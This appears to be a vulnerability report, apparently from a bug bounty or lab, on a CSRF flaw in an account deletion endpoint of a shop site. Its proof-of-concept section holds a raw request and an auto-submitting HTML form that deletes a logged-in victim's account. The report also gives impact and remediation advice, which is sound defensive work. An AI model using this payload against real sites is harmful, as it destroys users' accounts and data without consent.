## Title
ShopZone - CSRF in Account Deletion Endpoint

## Description
**Affected URL:** https://privacy.pwnedbox.site/index.php?action=delete (initiated from https://privacy.pwnedbox.site/index.php?action=account)

A Cross-Site Request Forgery (CSRF) vulnerability exists in the account deletion endpoint (`/index.php?action=delete`) on `privacy.pwnedbox.site`. When an authenticated user clicks **Delete My Account & Data**, the application sends an empty `POST` request relying solely on the `PHPSESSID` session cookie without validating an anti-CSRF token, checking `Origin`/`Referer` headers, or requiring password re-authentication. By tricking a logged-in user into visiting a malicious webpage or link containing an auto-submitting form, an attacker can permanently delete the victim's account and associated data without their consent.

## Steps to Reproduce
1. Log in to an account on `https://privacy.pwnedbox.site/` and navigate to **My Account** (`https://privacy.pwnedbox.site/index.php?action=account`).
2. Click **Delete My Account & Data** and intercept the `POST /index.php?action=delete` request in a proxy tool (e.g., Burp Suite) to verify that no CSRF token or body parameter is required.
3. Generate and host an HTML page containing an auto-submitting `POST` form targeting `https://privacy.pwnedbox.site/index.php?action=delete`.
4. Open the crafted CSRF link or page in the same browser session while authenticated to ShopZone and observe that the victim's account is immediately and permanently deleted (`https://privacy.pwnedbox.site/index.php?deleted=1`).

## POC (Proof of Concept)
**Target Endpoint:** `https://privacy.pwnedbox.site/index.php?action=delete`

**HTTP Request (Triggered Cross-Site):**
```http
POST /index.php?action=delete HTTP/2
Host: privacy.pwnedbox.site
Cookie: PHPSESSID=fbfb21757c4831db2739841b8fddc491
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

**CSRF HTML Payload:**
```html
<html>
  <body onload="document.forms['csrf-poc'].submit()">
    <form hidden name="csrf-poc" method="POST" action="[https://privacy.pwnedbox.site/index.php?action=delete](https://privacy.pwnedbox.site/index.php?action=delete)">
      <input type="submit" value="Submit">
    </form>
  </body>
</html>
```

**Visual Evidence:**
- **My Account** page (`privacy.pwnedbox.site/index.php?action=account`) showing the **Delete My Account & Data** action under the Danger Zone section.
  <img width="1662" height="936" alt="Screenshot 2026-11-30 162148" src="https://github.com/user-attachments/assets/7141d95c-a914-4a84-a6df-2a152a57c72f" />

- Proxy capture of `POST /index.php?action=delete` with `Content-Length: 0` and no anti-CSRF token.
  <img width="1097" height="827" alt="image" src="https://github.com/user-attachments/assets/c572e0e5-5195-44bd-8e59-61ffd51e2493" />

- CSRF PoC Generator creating the auto-submitting HTML form and shareable exploit link (`https://csrf.krazeplanet.com//api/get.php?id=948b97357...`).
  <img width="1898" height="677" alt="Screenshot 2026-11-30 162335" src="https://github.com/user-attachments/assets/e1aba772-3051-493f-9d2e-90fa9899d36e" />
  <img width="547" height="258" alt="Screenshot 2026-11-30 162358" src="https://github.com/user-attachments/assets/f3d3b845-c9b3-4833-b8f6-af3969dbcf6c" />

- Login redirect page (`privacy.pwnedbox.site/index.php?deleted=1`) confirming *"Your account and all associated data have been permanently deleted."
  <img width="1467" height="882" alt="image" src="https://github.com/user-attachments/assets/4809cffc-f32f-4b17-820e-9818633adf79" />


## Impact
Because the destructive account deletion action lacks CSRF protection and confirmation controls:
- **Permanent Account & Data Destruction:** Any authenticated ShopZone user who visits an attacker-controlled link suffers immediate, irreversible deletion of their account, order history, and saved addresses.
- **Denial of Service:** Legitimate customers are permanently locked out of their accounts and lose access to past purchase records.

## Remediation
1. **Implement Anti-CSRF Tokens:** Generate a cryptographically random, per-session or per-request CSRF token, embed it as a hidden input in the account deletion form, and verify it server-side using a constant-time comparison (`hash_equals()`) before deleting the account.
2. **Enforce `SameSite` Cookie Attributes:** Set `SameSite=Lax` or `SameSite=Strict` (alongside `HttpOnly` and `Secure`) on the `PHPSESSID` session cookie so browsers do not send session cookies on cross-site `POST` requests.
3. **Require Password Re-Authentication:** Require the user to enter their current password (and an explicit confirmation prompt) before processing destructive actions like permanent account deletion.
